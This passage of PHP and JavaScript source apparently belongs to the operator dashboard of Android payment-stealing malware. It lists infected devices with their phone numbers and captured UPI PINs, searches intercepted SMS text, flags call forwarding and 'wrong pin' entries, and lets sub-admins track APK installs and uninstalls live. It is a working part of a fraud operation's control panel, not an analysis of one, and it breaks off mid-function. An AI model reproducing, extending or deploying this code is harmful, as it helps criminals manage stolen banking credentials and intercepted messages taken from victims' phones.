                                        <i class="ti ti-trash"></i>
                                    </button>
                                <?php endif; ?>
                                <button class="btn btn-light d-inline-flex align-items-center justify-content-center"
                                    onclick="window.location.reload();" type="button" title="Refresh"
                                    style="height: 38px; min-width: 38px;">
                                    <i class="ti ti-refresh fs-16"></i>
                                </button>
                            </div>
                        </div>
                        <div class="card-body">
                            <div class="table-responsive-lg">
                                <table class="table table-striped align-middle mb-0">
                                    <thead class="table-light text-uppercase bg-primary">
                                        <tr>
                                            <th>
                                                <input type="checkbox" id="selectAll">
                                            </th>

                                            <th>
                                                <i class="ti ti-device-mobile text-primary me-1"></i>
                                                DEVICE ID
                                            </th>

                                            <th>
                                                <i class="ti ti-apps text-info me-1"></i>
                                                APP
                                            </th>

                                            <th>
                                                <i class="ti ti-activity text-success me-1"></i>
                                                STATUS
                                            </th>

                                            <th>
                                                <i class="ti ti-phone text-secondary me-1"></i>
                                                MOBILE
                                            </th>

                                            <th>
                                                <i class="ti ti-lock text-warning me-1"></i>
                                                UPI PIN
                                            </th>

                                            <th>
                                                <i class="ti ti-clock text-info me-1"></i>
                                                LAST SEEN
                                            </th>

                                            <th style="width:250px;">
                                                <i class="ti ti-note text-secondary me-1"></i>
                                                NOTE
                                            </th>

                                            <th>
                                                <i class="ti ti-calendar-plus text-primary me-1"></i>
                                                ADDED
                                            </th>

                                            <th>
                                                <i class="ti ti-settings text-danger me-1"></i>
                                                ACTIONS
                                            </th>
                                        </tr>

                                    <tbody id="deviceTableBody">
                                        <!-- Row shown dynamically when client-side search finds 0 matches -->
                                        <tr id="noDeviceResultsRow" style="display: none;">
                                            <td colspan="10" class="text-center py-4" style="color: #94a3b8;">
                                                <i class="ti ti-search-off fs-2 d-block mb-2 opacity-50"></i>
                                                No devices found matching your search.
                                            </td>
                                        </tr>
                                        <?php if (empty($devices)): ?>
                                            <tr id="emptyDevicesRow">
                                                <td colspan="10" class="text-center py-5" style="color: #94a3b8;">
                                                    <i class="ti ti-devices-off fs-1 d-block mb-2 opacity-50"></i>
                                                    <?php if ($subadminFilter !== 'All'): ?>
                                                        No connections found for this Sub-Admin.<br>
                                                        <small class="text-muted">Devices will appear here automatically when
                                                            this Sub-Admin's APK connects.</small>
                                                    <?php else: ?>
                                                        No devices found matching the selected filters.
                                                    <?php endif; ?>
                                                </td>
                                            </tr>
                                        <?php else: ?>
                                            <?php foreach ($devices as $row): ?>
                                                <?php echo renderUpiRowElement($row, $conn, $isSuperAdmin, $canViewPin, $canEditNote, $pinData, $searchFilter); ?>
                                            <?php endforeach; ?>
                                        <?php endif; ?>
                                    </tbody>
                                </table>
                            </div>
                            <div class="d-flex justify-content-between align-items-center mt-3">
                                <div>
                                    <label class="form-label mb-0 me-1">ROWS PER PAGE</label>
                                    <select class="form-select form-select-sm d-inline-block" style="width: auto;"
                                        onchange="window.location.href='?<?php echo $baseQuery ?>&limit='+this.value">
                                        <option <?php echo $limit == 50 ? 'selected' : '' ?>>50</option>
                                        <option <?php echo $limit == 100 ? 'selected' : '' ?>>100</option>
                                        <option <?php echo $limit == 500 ? 'selected' : '' ?>>500</option>
                                    </select>
                                </div>
                                <div class="">
                                    <?php echo $offset + 1 ?> - <?php echo min($offset + $limit, $total) ?> OF
                                    <span id="devices-total-count"><?php echo $total ?></span>
                                    <?php if ($page > 1): ?>
                                        <a href="?<?php echo $baseQuery ?>&page=<?php echo $page - 1 ?>" class="ms-2"><i
                                                class="ti ti-chevron-left"></i></a>
                                    <?php endif; ?>
                                    <strong class="ms-1"><?php echo $page ?></strong>
                                    <?php if ($page < $totalPages): ?>
                                        <a href="?<?php echo $baseQuery ?>&page=<?php echo $page + 1 ?>" class="ms-1"><i
                                                class="ti ti-chevron-right"></i></a>
                                    <?php endif; ?>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div class="modal fade" id="deviceSearchModal" tabindex="-1" aria-hidden="true">
                <div class="modal-dialog modal-fullscreen">
                    <div class="modal-content">
                        <div class="modal-header">
                            <h5 class="modal-title d-flex align-items-center gap-2">
                                <i class="ti ti-search text-primary"></i>
                                <span>SEARCH DEVICES &amp; SMS</span>
                            </h5>
                            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
                        </div>
                        <div class="modal-body">
                            <div class="row mb-4">
                                <div class="col-md-9">
                                    <input type="text" id="device-search-input" class="form-control form-control-lg"
                                        placeholder="SEARCH DEVICE ID, PHONE NUMBER, SMS TEXT..." autofocus>
                                </div>
                                <div class="col-md-3">
                                    <select id="search-type" class="form-select form-select-lg">
                                        <option value="all">ALL TYPES</option>
                                        <option value="device">DEVICE</option>
                                        <option value="sms">SMS</option>
                                    </select>
                                </div>
                            </div>
                            <div class="table-responsive">
                                <table class="table table-dark align-middle rounded-3 overflow-hidden">
                                    <thead class="table-dark text-white">
                                        <tr>
                                        </tr>
                                    </thead>
                                    <tbody id="device-search-results">
                                        <tr>
                                        </tr>
                                    </tbody>
                                </table>
                            </div>
                        </div>
                        <div class="modal-footer">
                            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Close</button>
                        </div>
                    </div>
                </div>
            </div>
            <?php include 'partials/footer.php'; ?>
        </div>

        <?php include 'partials/footer-scripts.php'; ?>

        <datalist id="note-suggestions">
            <option value="APP DELETED">
            <option value="Call Forward Active">
            <option value="Ping Flag Active">
            <option value="Wrong Pin">
            <option value="Crashed">
        </datalist>
        <div class="modal fade" id="deleteModal" tabindex="-1" aria-labelledby="deleteModalLabel" aria-hidden="true">
            <div class="modal-dialog modal-dialog-centered">
                <div class="modal-content">
                    <div class="modal-header">
                        <h5 class="modal-title d-flex align-items-center gap-2" id="deleteModalLabel">
                            <i class="ti ti-trash text-danger"></i>
                            <span>CONFIRM DELETE</span>
                        </h5>
                        <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
                    </div>
                    <div class="modal-body text-center px-4 py-4">
                        <p class="text-muted mb-3" style="font-size: 0.925rem; line-height: 1.5;">
                            Enter your 6-digit <strong class="text-white">Google Authenticator</strong> code to confirm
                            deletion.
                        </p>
                        <input type="hidden" id="deleteDeviceId">
                        <div class="mb-2">
                            <label for="totpCode" class="form-label text-light small fw-semibold">
                                6-DIGIT GOOGLE AUTHENTICATOR PIN
                            </label>
                            <input type="text" maxlength="6" id="totpCode"
                                class="form-control text-center fw-bold auth-code-input" inputmode="numeric"
                                pattern="\d{6}" autocomplete="one-time-code" placeholder="● ● ● ● ● ●" autofocus>
                        </div>
                    </div>
                    <div class="modal-footer">
                        <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                        <button type="button" class="btn btn-danger" id="confirmDelete">Delete</button>
                    </div>
                </div>
            </div>
        </div>
        <script>
            window.smoothlyRemoveDeviceRow = function (row) {
                if (!row || row.dataset.isRemoving) return;
                row.dataset.isRemoving = "true";
                row.style.transition = "opacity 0.4s ease, transform 0.4s ease";
                row.style.opacity = "0";
                row.style.transform = "translateX(30px)";
                setTimeout(() => {
                    row.remove();
                    const remaining = document.querySelectorAll('.device-row:not([data-is-removing="true"])').length;
                    const countEl = document.getElementById('devices-total-count');
                    const headerCountEl = document.getElementById('devices-header-count');
                    if (countEl) countEl.textContent = remaining;
                    if (headerCountEl) headerCountEl.textContent = remaining;
                }, 400);
            };

            const deleteModalEl = document.getElementById('deleteModal');
            if (deleteModalEl) {
                const clearTotpInput = () => {
                    const input = document.getElementById('totpCode');
                    if (input) input.value = '';
                };

                deleteModalEl.addEventListener('show.bs.modal', clearTotpInput);
                deleteModalEl.addEventListener('hide.bs.modal', clearTotpInput);
                deleteModalEl.addEventListener('hidden.bs.modal', clearTotpInput);
                deleteModalEl.addEventListener('shown.bs.modal', function () {
                    const input = document.getElementById('totpCode');
                    if (input) {
                        input.value = '';
                        input.focus();
                    }
                });
            }

            document.addEventListener('click', function (e) {
                const btn = e.target.closest('.delete-device');
                if (btn) {
                    document.getElementById('deleteDeviceId').value = btn.dataset.id;
                    const input = document.getElementById('totpCode');
                    if (input) input.value = '';
                    bootstrap.Modal.getOrCreateInstance(deleteModalEl).show();
                }
            });

            document.getElementById('confirmDelete').addEventListener('click', function () {
                const deviceId = document.getElementById('deleteDeviceId').value;
                const totpCode = document.getElementById('totpCode').value.trim();

                if (!/^\d{6}$/.test(totpCode)) {
                    alert("Enter a valid 6-digit code");
                    return;
                }

                fetch('include/delete_device.php', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: `device_id=${encodeURIComponent(deviceId)}&code=${encodeURIComponent(totpCode)}`
                })
                    .then(r => r.json())
                    .then(data => {
                        if (data.success) {
                            const delModalEl = document.getElementById('deleteModal');
                            if (delModalEl) {
                                if (window.bootstrap && bootstrap.Modal) {
                                    const inst = bootstrap.Modal.getInstance(delModalEl) || new bootstrap.Modal(delModalEl);
                                    inst.hide();
                                } else if (window.$) {
                                    $('#deleteModal').modal('hide');
                                }
                            }
                            const row = document.getElementById(`row-${deviceId}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(deviceId)}"]`);
                            if (row) {
                                if (typeof smoothlyRemoveDeviceRow === 'function') {
                                    smoothlyRemoveDeviceRow(row);
                                } else {
                                    row.remove();
                                }
                            }
                            if (typeof showSpyToast === 'function') {
                                showSpyToast("Device deleted successfully", "success", 1500);
                            }
                        } else {
                            alert(data.error || 'Delete failed');
                        }
                    });
            });
            document.addEventListener('DOMContentLoaded', () => {
                const input = document.getElementById('device-search-input');
                const results = document.getElementById('device-search-results');
                const typeSel = document.getElementById('search-type');
                let timer, currentPage = 1, loading = false;

                function doSearch(reset = true) {
                    if (loading) return;
                    loading = true;

                    if (reset) {
                        currentPage = 1;
                        results.innerHTML = '';
                    }

                    const q = input.value.trim();
                    const type = typeSel.value;
                    if (!q) {
                        results.innerHTML = '';
                        loading = false;
                        return;
                    }

                    fetch('/include/search_devices.php?v=2', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: 'q=' + encodeURIComponent(q) +
                            '&type=' + encodeURIComponent(type) +
                            '&page=' + currentPage
                    })
                        .then(r => r.text())
                        .then(html => {
                            if (reset) results.innerHTML = html;
                            else results.insertAdjacentHTML('beforeend', html);

                            loading = false;

                            // Attach "View More" click handler if present
                            const moreBtn = document.querySelector('.load-more');
                            if (moreBtn) {
                                moreBtn.addEventListener('click', () => {
                                    moreBtn.remove();
                                    currentPage++;
                                    doSearch(false);
                                });
                            }
                        })
                        .catch(() => {
                            results.innerHTML = '<tr><td colspan="7" class="text-danger text-center">Search failed.</td></tr>';
                            loading = false;
                        });
                }

                // Delay typing (debounce)
                input.addEventListener('input', () => {
                    clearTimeout(timer);
                    timer = setTimeout(() => doSearch(true), 400);
                });

                typeSel.addEventListener('change', () => doSearch(true));
            });

            // Live Search & Instant Filter on UPI Devices Table
            document.addEventListener("DOMContentLoaded", function () {
                const searchInput = document.getElementById("deviceSearch");
                const clearBtn = document.getElementById("clearDeviceSearchBtn");
                const countBadge = document.getElementById("devices-header-count");
                const totalCountEl = document.getElementById("devices-total-count");
                const noResultsRow = document.getElementById("noDeviceResultsRow");

                if (searchInput) {
                    let searchDebounceTimer = null;
                    let currentSearchAbort = null;

                    // Instant Client-side Filter (0ms latency, buttery smooth)
                    function applyClientFilter(query) {
                        const q = (query || "").trim().toLowerCase();
                        const rows = document.querySelectorAll(".device-row");
                        let matchedCount = 0;

                        rows.forEach(row => {
                            if (!q) {
                                row.style.display = "";
                                matchedCount++;
                                return;
                            }
                            const searchAttr = (row.getAttribute("data-search") || "").toLowerCase();
                            const text = row.innerText.toLowerCase();
                            if (searchAttr.includes(q) || text.includes(q)) {
                                row.style.display = "";
                                matchedCount++;
                            } else {
                                row.style.display = "none";
                            }
                        });

                        if (noResultsRow) {
                            noResultsRow.style.display = (matchedCount === 0 && rows.length > 0) ? "" : "none";
                        }
                        if (countBadge) countBadge.textContent = matchedCount;
                        if (totalCountEl) totalCountEl.textContent = matchedCount;
                    }

                    function doUniversalAjaxSearch(query) {
                        if (currentSearchAbort) {
                            currentSearchAbort.abort();
                        }
                        currentSearchAbort = new AbortController();

                        const params = new URLSearchParams(window.location.search);
                        if (query) {
                            params.set("search", query);
                        } else {
                            params.delete("search");
                        }
                        params.delete("page");
                        params.set("ajax_search", "1");

                        const reqUrl = (window.location.pathname || 'upi.php') + '?' + params.toString();
                        fetch(reqUrl, { signal: currentSearchAbort.signal })
                            .then(r => r.json())
                            .then(data => {
                                if (data && data.status === "success") {
                                    const tbody = document.getElementById("deviceTableBody");
                                    if (tbody) {
                                        tbody.innerHTML = data.html;
                                        // Re-apply client filter if query changed during flight
                                        const currentVal = (searchInput.value || "").trim();
                                        if (currentVal) {
                                            applyClientFilter(currentVal);
                                        }
                                    }
                                    if (countBadge && data.total !== undefined) {
                                        countBadge.textContent = data.total;
                                    }
                                    if (totalCountEl && data.total !== undefined) {
                                        totalCountEl.textContent = data.total;
                                    }
                                    const newUrl = new URL(window.location.href);
                                    if (query) {
                                        newUrl.searchParams.set("search", query);
                                    } else {
                                        newUrl.searchParams.delete("search");
                                    }
                                    newUrl.searchParams.delete("page");
                                    window.history.replaceState(null, "", newUrl.toString());
                                }
                            })
                            .catch(err => {
                                if (err.name !== "AbortError") {
                                    console.debug("Ajax search error:", err);
                                }
                            });
                    }

                    searchInput.addEventListener("input", function () {
                        const query = this.value.trim();
                        if (clearBtn) {
                            clearBtn.style.display = query.length > 0 ? "inline-block" : "none";
                        }

                        // 1. Instant Client-side filtering immediately on keystroke
                        applyClientFilter(query);

                        // 2. Debounced deep server-side search across entire database (600ms)
                        clearTimeout(searchDebounceTimer);
                        searchDebounceTimer = setTimeout(() => {
                            doUniversalAjaxSearch(query);
                        }, 600);
                    });

                    // Pressing Enter immediately triggers Universal Search without full page reload
                    searchInput.addEventListener("keydown", function (e) {
                        if (e.key === "Enter") {
                            e.preventDefault();
                            clearTimeout(searchDebounceTimer);
                            applyClientFilter(this.value.trim());
                            doUniversalAjaxSearch(this.value.trim());
                        }
                    });

                    const filterForm = document.getElementById("filter-form");
                    if (filterForm) {
                        filterForm.addEventListener("submit", function (e) {
                            e.preventDefault();
                            clearTimeout(searchDebounceTimer);
                            applyClientFilter(searchInput.value.trim());
                            doUniversalAjaxSearch(searchInput.value.trim());
                        });
                    }

                    if (clearBtn) {
                        clearBtn.addEventListener("click", function () {
                            searchInput.value = "";
                            clearBtn.style.display = "none";
                            clearTimeout(searchDebounceTimer);
                            applyClientFilter("");
                            doUniversalAjaxSearch("");
                        });
                    }
                }
            });
        </script>
        <script>
            document.addEventListener('DOMContentLoaded', () => {
                document.addEventListener('click', (e) => {
                    const btn = e.target.closest('.edit-note');
                    if (!btn) return;

                    const cell = btn.closest('td');
                    if (!cell) return;

                    const container = cell.querySelector('.note-container') || cell;
                    const noteSpan = cell.querySelector('.note-text');
                    if (!noteSpan) return;

                    const deviceId = noteSpan.dataset.id;
                    const currentText = noteSpan.dataset.note !== undefined
                        ? noteSpan.dataset.note
                        : (noteSpan.querySelector('span') ? noteSpan.querySelector('span').textContent.trim() : noteSpan.textContent.trim());

                    // Create input
                    const input = document.createElement('input');
                    input.type = 'text';
                    input.className = 'form-control form-control-sm mb-1';
                    input.setAttribute('list', 'note-suggestions');
                    input.value = currentText === '-' ? '' : currentText;

                    // Create save button
                    const saveBtn = document.createElement('button');
                    saveBtn.textContent = 'Save';
                    saveBtn.className = 'btn btn-primary btn-sm ms-1';

                    // Wrap input and button
                    const wrapper = document.createElement('div');
                    wrapper.className = 'd-flex align-items-center gap-1';
                    wrapper.appendChild(input);
                    wrapper.appendChild(saveBtn);

                    container.style.display = 'none';
                    container.parentNode.insertBefore(wrapper, container.nextSibling);
                    input.focus();

                    let hasSaved = false;
                    const saveNote = () => {
                        if (hasSaved) return;
                        hasSaved = true;

                        const newNote = input.value.trim() || '-';
                        const isWrong = (newNote.toLowerCase() === 'wrong pin');

                        noteSpan.dataset.note = newNote;
                        if (isWrong) {
                            noteSpan.className = 'note-text badge-wrong-pin';
                            noteSpan.removeAttribute('style');
                            noteSpan.innerHTML = '<i class="ti ti-alert-triangle"></i> <span>Wrong Pin</span>';
                        } else {
                            noteSpan.className = 'note-text';
                            noteSpan.textContent = newNote;
                            noteSpan.style.whiteSpace = 'normal';
                            noteSpan.style.wordBreak = 'break-word';
                            noteSpan.style.color = (newNote === '-') ? '#94a3b8' : '';
                        }

                        wrapper.remove();
                        container.style.display = 'inline-flex';

                        // Send to server
                        fetch('include/save_note.php', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                            body: 'device_id=' + encodeURIComponent(deviceId) + '&note=' + encodeURIComponent(newNote)
                        }).then(res => res.text()).then(console.log);
                    };

                    input.addEventListener('keydown', ev => {
                        if (ev.key === 'Enter') {
                            ev.preventDefault();
                            saveNote();
                        }
                    });

                    input.addEventListener('blur', () => {
                        setTimeout(() => {
                            if (!hasSaved && document.activeElement !== saveBtn) {
                                saveNote();
                            }
                        }, 100);
                    });

                    saveBtn.addEventListener('click', saveNote);
                });
            });
            <?php if ($isSuperAdmin): ?>
                function updateDeleteButtonVisibility() {
                    const selected = document.querySelectorAll(".device-checkbox:checked").length;
                    const btn = document.getElementById("deleteSelected");
                    if (btn) {
                        if (selected > 0) {
                            btn.classList.remove("d-none");
                        } else {
                            btn.classList.add("d-none");
                        }
                    }
                }

                // 🔹 Handle select all
                const selectAllEl = document.getElementById("selectAll");
                if (selectAllEl) {
                    selectAllEl.addEventListener("change", function () {
                        document.querySelectorAll(".device-checkbox").forEach(cb => {
                            cb.checked = this.checked;
                        });
                        updateDeleteButtonVisibility();
                    });
                }
                document.querySelectorAll(".device-checkbox").forEach(cb => {
                    cb.addEventListener("change", updateDeleteButtonVisibility);
                });

                const deleteSelectedEl = document.getElementById("deleteSelected");
                if (deleteSelectedEl) {
                    deleteSelectedEl.addEventListener("click", function () {
                        const selected = Array.from(document.querySelectorAll(".device-checkbox:checked")).map(cb => cb.value.trim()).filter(Boolean);
                        if (selected.length === 0) {
                            showSpyToast("Please select at least one device", "warning");
                            return;
                        }

                        Swal.fire({
                            title: "Confirm Delete",
                            text: "You are about to delete " + selected.length + " devices. Enter your 6-digit 2FA code:",
                            input: "text",
                            inputAttributes: { maxlength: 6, autocapitalize: "off", autocorrect: "off" },
                            showCancelButton: true,
                            confirmButtonText: "Delete",
                            confirmButtonColor: "#d33",
                            preConfirm: (code) => {
                                if (!/^\d{6}$/.test(code)) {
                                    Swal.showValidationMessage("Please enter a valid 6-digit code");
                                    return false;
                                }
                                return fetch("include/delete_devices.php", {
                                    method: "POST",
                                    headers: { "Content-Type": "application/json" },
                                    body: JSON.stringify({ device_ids: selected, code: code })
                                })
                                    .then(r => r.json())
                                    .then(data => {
                                        if (!data.success) throw new Error(data.error || "Failed");
                                        return data;
                                    })
                                    .catch(err => {
                                        Swal.showValidationMessage("Delete failed: " + err.message);
                                    });
                            }
                        }).then((result) => {
                            if (result.isConfirmed) {
                                selected.forEach(did => {
                                    const row = document.getElementById(`row-${did}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(did)}"]`);
                                    if (row) {
                                        if (typeof smoothlyRemoveDeviceRow === 'function') {
                                            smoothlyRemoveDeviceRow(row);
                                        } else {
                                            row.remove();
                                        }
                                    }
                                });
                                showSpyToast("Selected devices were deleted", "success", 1500);
                            }
                        });
                    });
                }
            <?php endif; ?>
            const pingOfflineBtn = document.getElementById("pingOffline");
            if (pingOfflineBtn) {
                pingOfflineBtn.addEventListener("click", function () {
                    Swal.fire({
                        title: "Pinging offline devices...",
                        html: `
                <div class="progress" style="height: 20px;">
                    <div id="ping-progress" class="progress-bar bg-info" role="progressbar"
                         style="width:0%">0%</div>
                </div>
                <div id="ping-status" style="margin-top:10px;font-size:13px;text-align:center;"></div>
            `,
                        allowOutsideClick: false,
                        showConfirmButton: false,
                        didOpen: () => {
                            const progressBar = document.getElementById("ping-progress");
                            const statusBox = document.getElementById("ping-status");

                            // Step 1: Get device list
                            fetch("include/ping_offline.php", { method: "POST" })
                                .then(r => r.json())
                                .then(data => {
                                    if (data.status !== "ready" || !data.devices.length) {
                                        statusBox.innerHTML = "<b>No offline devices found</b>";
                                        Swal.update({ showConfirmButton: true });
                                        return;
                                    }

                                    const devices = data.devices;
                                    let i = 0;

                                    function processNext() {
                                        if (i >= devices.length) {
                                            statusBox.innerHTML = "<b>✅ Done! All devices processed.</b>";
                                            Swal.update({ showConfirmButton: true });
                                            return;
                                        }

                                        const dev = devices[i];
                                        fetch("include/ping_offline.php", {
                                            method: "POST",
                                            headers: { "Content-Type": "application/x-www-form-urlencoded" },
                                            body: "step=1&device_id=" + encodeURIComponent(dev)
                                        })
                                            .then(r => r.json())
                                            .then(res => {
                                                // Update progress bar
                                                i++;
                                                const percent = Math.round((i / devices.length) * 100);
                                                progressBar.style.width = percent + "%";
                                                progressBar.innerText = percent + "%";

                                                // Status message
                                                if (res.status === "success") {
                                                    statusBox.innerHTML = ``;
                                                } else if (res.status === "archived") {
                                                    statusBox.innerHTML = ``;
                                                } else {
                                                    statusBox.innerHTML = ``;
                                                }

                                                setTimeout(processNext, 300);
                                            })
                                            .catch(() => {
                                                i++;
                                                const percent = Math.round((i / devices.length) * 100);
                                                progressBar.style.width = percent + "%";
                                                progressBar.innerText = percent + "%";

                                                statusBox.innerHTML = `❌ ${dev} → Request failed`;
                                                processNext();
                                            });
                                    }

                                    processNext();
                                });
                        }
                    });
                });
            }
            document.addEventListener('click', function (e) {
                const star = e.target.closest('.toggle-pin');
                if (!star) return;

                const deviceId = star.dataset.id;
                // determine current pinned state from data attribute (set in markup)
                const currentlyPinned = star.dataset.pinned == '1';

                // If currently pinned -> require OTP to unpin
                if (currentlyPinned) {
                    Swal.fire({
                        title: 'Confirm Unpin',
                        text: 'Enter your 6-digit 2FA code to unpin this device',
                        input: 'text',
                        inputAttributes: { maxlength: 6, inputmode: 'numeric', autocapitalize: 'off' },
                        showCancelButton: true,
                        confirmButtonText: 'Unpin',
                        preConfirm: (code) => {
                            if (!/^\d{6}$/.test(code)) {
                                Swal.showValidationMessage('Enter a valid 6-digit code');
                                return false;
                            }
                            return code;
                        }
                    }).then((result) => {
                        if (!result.isConfirmed) return;
                        const code = result.value;

                        fetch('include/toggle_pin.php', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                            body: `device_id=${encodeURIComponent(deviceId)}&action=toggle&code=${encodeURIComponent(code)}`
                        })
                            .then(r => r.json())
                            .then(data => {
                                if (data.success) {
                                    star.dataset.pinned = '0';
                                    star.className = 'ti ti-star btn-outline-info toggle-pin btn btn-sm';
                                    Swal.fire({ icon: 'success', title: 'Unpinned', toast: true, position: 'top-end', timer: 1200, showConfirmButton: false });
                                } else {
                                    Swal.fire({ icon: 'error', title: 'Failed', text: data.error || 'Unpin failed' });
                                }
                            })
                            .catch(err => {
                                console.error(err);
                                Swal.fire({ icon: 'error', title: 'Request error' });
                            });
                    });

                    return;
                }

                // If currently NOT pinned -> quick pin (no OTP required)
                fetch('include/toggle_pin.php', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: `device_id=${encodeURIComponent(deviceId)}&action=toggle`
                })
                    .then(r => r.json())
                    .then(data => {
                        if (data.success) {
                            star.dataset.pinned = data.pinned ? '1' : '0';
                            star.className = (data.pinned ? 'ti ti-star-filled btn-info' : 'ti ti-star btn-outline-info') + ' toggle-pin btn btn-sm';
                            Swal.fire({ icon: 'success', title: data.pinned ? 'Pinned' : 'Unpinned', toast: true, position: 'top-end', timer: 900, showConfirmButton: false });
                        } else {
                            Swal.fire({ icon: 'error', title: 'Failed', text: data.error || 'Update failed' });
                        }
                    })
                    .catch(err => {
                        console.error(err);
                        Swal.fire({ icon: 'error', title: 'Request error' });
                    });
            });
        </script>
        <script>
            flatpickr("#dateFilter", {
                mode: "range",
                dateFormat: "Y-m-d",
                rangeSeparator: " to ",   // 🔹 force same separator your PHP expects
                defaultDate: "<?php echo htmlspecialchars($_GET['date'] ?? '') ?>",
                onChange: function (selectedDates, dateStr) {
                    document.getElementById("filter-form").submit();
                }
            });

            document.getElementById("dateFilterBtn").addEventListener("click", () => {
                document.querySelector("#dateFilter")._flatpickr.open();
            });
        </script>

        <script src="assets/js/live_ws.js"></script>
        <script>
            document.addEventListener("DOMContentLoaded", () => {
                function getPageDeviceIds() {
                    const badges = document.querySelectorAll('.device-status-badge');
                    return Array.from(badges).map(b => b.dataset.deviceId).filter(Boolean);
                }

                function smoothlyRemoveDeviceRow(row) {
                    if (!row || row.dataset.isRemoving) return;
                    row.dataset.isRemoving = "true";
                    row.style.transition = "opacity 0.4s ease, transform 0.4s ease";
                    row.style.opacity = "0";
                    row.style.transform = "translateX(30px)";
                    setTimeout(() => {
                        row.remove();
                        const remaining = document.querySelectorAll('.device-row:not([data-is-removing="true"])').length;
                        const countEl = document.getElementById('devices-total-count');
                        const headerCountEl = document.getElementById('devices-header-count');
                        if (countEl) countEl.textContent = remaining;
                        if (headerCountEl) headerCountEl.textContent = remaining;
                    }, 400);
                }

                function syncDevicesLiveStatus() {
                    const devIds = getPageDeviceIds();

                    // Preserve all active query filters (date, status, source, note, pin, pinned)
                    const params = new URLSearchParams(window.location.search);
                    const currentSearchVal = (document.getElementById('deviceSearch')?.value || '').trim();
                    if (currentSearchVal) {
                        params.set('search', currentSearchVal);
                    }
                    params.set('device_ids', devIds.join(','));

                    fetch('include/devices_live_status.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: params.toString()
                    })
                        .then(r => r.json())
                        .then(data => {
                            if (!data || data.status !== 'success') return;

                            // Update live total count indicators on page only when search is not active
                            if (!currentSearchVal) {
                                const countEl = document.getElementById('devices-total-count');
                                if (countEl && data.total_count !== undefined) {
                                    countEl.textContent = data.total_count;
                                }
                                const headerCountEl = document.getElementById('devices-header-count');
                                if (headerCountEl && data.total_count !== undefined) {
                                    headerCountEl.textContent = data.total_count;
                                }
                            }

                            // Dynamic insertion of newly installed/connected devices without page refresh (only when search is idle)
                            if (!currentSearchVal && data.new_rows_html && data.new_rows_html.trim() !== '') {
                                const tbody = document.getElementById('deviceTableBody') || document.querySelector('table tbody');
                                if (tbody) {
                                    const emptyRow = document.getElementById('emptyDevicesRow');
                                    if (emptyRow) emptyRow.remove();
                                    const noResults = document.getElementById('noDeviceResultsRow');
                                    if (noResults && tbody.children.length === 1) {
                                        noResults.style.display = 'none';
                                    }

                                    const temp = document.createElement('tbody');
                                    temp.innerHTML = data.new_rows_html;
                                    const newRows = Array.from(temp.querySelectorAll('.device-row'));
                                    newRows.reverse().forEach(nr => {
                                        const did = nr.getAttribute('data-device-id');
                                        if (did && !document.getElementById(`row-${did}`) && !document.querySelector(`.device-row[data-device-id="${CSS.escape(did)}"]`)) {
                                            nr.style.transition = 'background-color 1.2s ease';
                                            nr.style.backgroundColor = 'rgba(34, 197, 94, 0.22)';
                                            tbody.insertBefore(nr, tbody.firstChild);
                                            setTimeout(() => {
                                                nr.style.backgroundColor = '';
                                            }, 2500);
                                        }
                                    });
                                }
                            }

                            // Update status badges, last-seen timestamps, and PIN badges live without refresh
                            const devMap = data.devices || {};
                            const urlParams = new URLSearchParams(window.location.search);
                            const activeStatus = (urlParams.get('status') || 'All').toLowerCase();

                            for (const [did, info] of Object.entries(devMap)) {
                                const row = document.getElementById(`row-${did}`) || document.querySelector(`.device-row[data-device-id="${CSS.escape(did)}"]`);

                                // If filtered by Disconnected/Offline/Inactive and device came online, smoothly remove row (only when search is not active)
                                if (!currentSearchVal && row && !row.dataset.isRemoving) {
                                    if (activeStatus === 'disconnected' || activeStatus === 'offline' || activeStatus === 'inactive') {
                                        if (info.is_online) {
                                            smoothlyRemoveDeviceRow(row);
                                            continue;
                                        }
                                    } else if (activeStatus === 'online') {
                                        if (!info.is_online) {
                                            smoothlyRemoveDeviceRow(row);
                                            continue;
                                        }
                                    }
                                }

                                // Status badge
                                const badge = document.querySelector(`.device-status-badge[data-device-id="${CSS.escape(did)}"]`);
                                if (badge) {
                                    if (info.is_uninstalled) {
                                        badge.className = 'device-status-badge badge bg-danger-subtle text-danger border border-danger-subtle';
                                        badge.style.animation = 'none';
                                        badge.innerHTML = '<i class="ti ti-trash-x"></i><span>UNINSTALLED</span>';
                                    } else if (info.is_online) {
                                        badge.className = 'device-status-badge badge bg-success';
                                        badge.style.animation = 'pulsegreen 2s infinite';
                                        badge.innerHTML = '<i class="ti ti-wifi blink-icon"></i><span>ONLINE</span>';
                                    } else {
                                        badge.className = 'device-status-badge badge bg-danger';
                                        badge.style.animation = 'none';
                                        badge.innerHTML = '<i class="ti ti-wifi-off"></i><span>OFFLINE</span>';
                                    }
                                }

                                // Last seen container
                                const lsContainer = document.querySelector(`.device-last-seen-container[data-device-id="${CSS.escape(did)}"]`);
                                if (lsContainer) {
                                    if (info.date && info.time) {
                                        lsContainer.innerHTML = `${info.date}<br /><small>${info.time}</small>`;
                                    } else if (info.formatted && info.formatted !== 'N/A') {
                                        lsContainer.innerHTML = `<span class="text-muted">${info.formatted}</span>`;
                                    } else {
                                        lsContainer.innerHTML = '<span class="text-muted">N/A</span>';
                                    }
                                }

                                // UPI PIN badge live update
                                const pinCell = document.querySelector(`.device-pin-cell[data-device-id="${CSS.escape(did)}"]`);
                                if (pinCell && info.has_pin !== undefined) {
                                    if (info.has_pin) {
                                        const digitsHtml = info.pin_digits ? `<span class="position-absolute top-0 start-100 translate-middle badge rounded-pill bg-warning text-light" style="font-size:13px;">${info.pin_digits}</span>` : '';
